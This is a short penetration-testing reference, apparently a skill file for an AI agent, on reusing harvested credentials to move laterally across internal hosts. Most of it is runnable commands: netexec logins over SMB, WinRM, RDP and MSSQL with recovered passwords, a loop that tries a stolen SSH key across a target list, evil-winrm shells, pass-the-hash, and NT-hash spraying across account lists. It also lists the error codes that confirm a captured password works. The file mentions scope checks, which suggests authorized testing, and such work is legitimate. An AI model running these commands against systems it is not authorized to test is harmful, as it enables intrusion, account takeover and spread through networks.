# Non-AD Credential Reuse Across Hosts

Tunneling to reach sibling hosts: the `references/pivot-*` references.

## Non-AD Credential Reuse

Try harvested credentials against sibling hosts before assuming a dead end —
from the shell you already hold, not just over SSH/SMB:

```bash
# SMB + SSH
netexec smb $INTERNAL_TARGETS -u admin -p 'recovered_password' --local-auth
for host in $(cat targets.txt); do ssh -i recovered_key -o ConnectTimeout=3 user@$host 'whoami'; done

# WinRM — one-shot commands and pass-the-hash from the pod, interactive via a session
nxc winrm $INTERNAL_TARGETS -u $USER -p 'recovered_password' -x 'whoami'      # exec form: skill_ref('internal-methodology', 'exec-safe-tools')
evil-winrm -i $TARGET -u $USER -p 'recovered_password'                          # interactive: session_open … (references/remote-access.md § WinRM)
nxc winrm $INTERNAL_TARGETS -u $USER -H $NTHASH -x 'whoami'

# RDP — non-interactive reachability via nxc; Restricted Admin /pth, tscon and GUI via remote-access.md
nxc rdp $INTERNAL_TARGETS -u $USER -p 'recovered_password'                      # references/remote-access.md § RDP

# MSSQL — query and command execution with a recovered SQL/domain login
nxc mssql $INTERNAL_TARGETS -u $USER -p 'recovered_password' -q 'SELECT SUSER_SNAME()'
mssqlclient.py $DOMAIN/$USER:'recovered_password'@$TARGET                        # interactive shell over TDS (references/databases-mssql.md § MSSQL)
```

AD pass-the-hash/ticket → `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`/`skill_ref('ad-methodology', 'kerberos')`).

## Reuse across accounts, including NT hashes

A recovered NT hash is sprayed pass-the-hash across the account list exactly
as a password is — same lockout care — because two accounts set with the same
password share the same NT hash; role-separated accounts (a developer and an
approver, an admin and its day-to-day user) are the usual hit:

```bash
nxc smb $INTERNAL_TARGETS -u users.txt -H $NTHASH --no-bruteforce --continue-on-success
```

When a config file holds several credential lines that look alike, test each
value separately against each account before recording any as dead —
near-identical stale copies sit next to the live one.

Read the refusal code before calling a value wrong: `STATUS_LOGON_FAILURE`
is a wrong password, while `STATUS_ACCOUNT_DISABLED`, `STATUS_ACCOUNT_EXPIRED`,
`STATUS_LOGON_TYPE_NOT_GRANTED` and `STATUS_PASSWORD_MUST_CHANGE` mean the
password was accepted and the account itself is restricted — that class
proves the value.

## Next steps

New host reached → re-confirm scope → `references/recon.md` on the new segment.
Pivot up → for each host it reaches, a TCP connect through it decides the reach you record
(`reach=direct` through a TUN route, `reach=via <proxy>` through a SOCKS proxy) → the row's objective.
Severity framing for pivot chains → `internal-methodology`.
